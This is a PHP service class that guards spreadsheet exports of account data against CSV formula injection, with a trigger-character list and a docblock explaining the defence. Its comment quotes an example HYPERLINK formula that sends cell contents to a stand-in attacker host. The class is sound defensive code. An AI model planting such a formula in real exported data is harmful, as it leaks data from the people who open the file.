<?php

declare(strict_types=1);

namespace App\Modules\Accounts\Services;

use PhpOffice\PhpSpreadsheet\Cell\DataType;
use PhpOffice\PhpSpreadsheet\Worksheet\Worksheet;

/**
 * Writes an exported value so a spreadsheet cannot execute it.
 *
 * Every value in an account export is operator-entered or CSV-imported text —
 * account names, notes, hierarchy names, identifiers. A cell whose text starts
 * with `=`, `+`, `-` or `@` is a formula to Excel, LibreOffice and Sheets, so
 * an imported account name of `=HYPERLINK("http://attacker/"&A1,"invoice")`
 * becomes a live link in the file an employee opens. That is CSV injection, and
 * the export is the delivery vehicle.
 *
 * Two formats, two mechanisms, because they are genuinely different problems:
 *
 *  - **XLSX has cell types.** Writing with an explicit string type stores the
 *    value as a shared string rather than a formula. The visible content is
 *    byte-for-byte what was exported, nothing is prefixed, and a re-import
 *    reads back exactly what went in. This is the safe path and it is used
 *    whenever the format allows it.
 *
 *  - **CSV has no types at all.** A cell is a run of characters; what the
 *    spreadsheet does with it on open is decided entirely by that text. There
 *    is no library setting that changes it — PhpSpreadsheet's CSV writer emits
 *    the value, and only the value. Neutralising therefore has to alter the
 *    text, and the conventional way is a single leading apostrophe.
 *    See `neutralise()` for the round-trip implication.
 *
 * Genuinely numeric values pass through as numbers, so a future numeric column
 * keeps its type and does not become text.
 */
final class SpreadsheetSafeCell
{
    /**
     * Characters that make a spreadsheet treat the rest of the cell as a
     * formula. Tab and carriage return are included because Excel strips them
     * and then re-reads what follows, which reaches the same place.
     *
     * @var list<string>
     */
    private const FORMULA_TRIGGERS = ['=', '+', '-', '@', "\t", "\r"];

    /** Prefixed to a dangerous CSV value; spreadsheets read the rest as text. */
    private const CSV_GUARD = "'";

    public static function isDangerous(?string $value): bool
    {
        if ($value === null || $value === '') {
            return false;
        }

        return in_array(mb_substr($value, 0, 1), self::FORMULA_TRIGGERS, true);
    }

    /**
     * The CSV form of a value.
     *
     * Only values that actually begin with a trigger are altered, so ordinary
     * text, dates and statuses are emitted untouched.
     *
     * **Round-trip implication:** a neutralised CSV cell carries one extra
     * leading apostrophe, which is visible when the file is opened as text and
     * is part of the value if the file is fed straight back into the importer.
     * XLSX has no such cost, which is why it is the format to prefer for a
     * round trip. Anything re-importing a CSV this service produced must strip
     * a single leading apostrophe from a value that starts with one followed by
     * a trigger character.
     */
    public static function neutralise(?string $value): ?string
    {
        return self::isDangerous($value) ? self::CSV_GUARD.$value : $value;
    }

    /**
     * Puts one value into one cell, safely, for the given export format.
     *
     * @param  string  $format  `xlsx` or `csv`
     */
    public static function put(
        Worksheet $sheet,
        int $column,
        int $row,
        string|int|float|null $value,
        string $format,
    ): void {
        $cell = $sheet->getCell([$column, $row]);

        if ($value === null) {
            $cell->setValueExplicit('', DataType::TYPE_STRING);

            return;
        }

        // A real number stays a number: no leading-zero loss to worry about and
        // no formula risk, since a numeric cell is never parsed as one.
        if (is_int($value) || is_float($value)) {
            $cell->setValueExplicit($value, DataType::TYPE_NUMERIC);

            return;
        }

        // Everything else is text, and is written as text explicitly. That is
        // also what keeps an account number like `0500` from losing its zeros
        // to numeric coercion.
        $cell->setValueExplicit(
            $format === 'csv' ? (string) self::neutralise($value) : $value,
            DataType::TYPE_STRING,
        );
    }
}
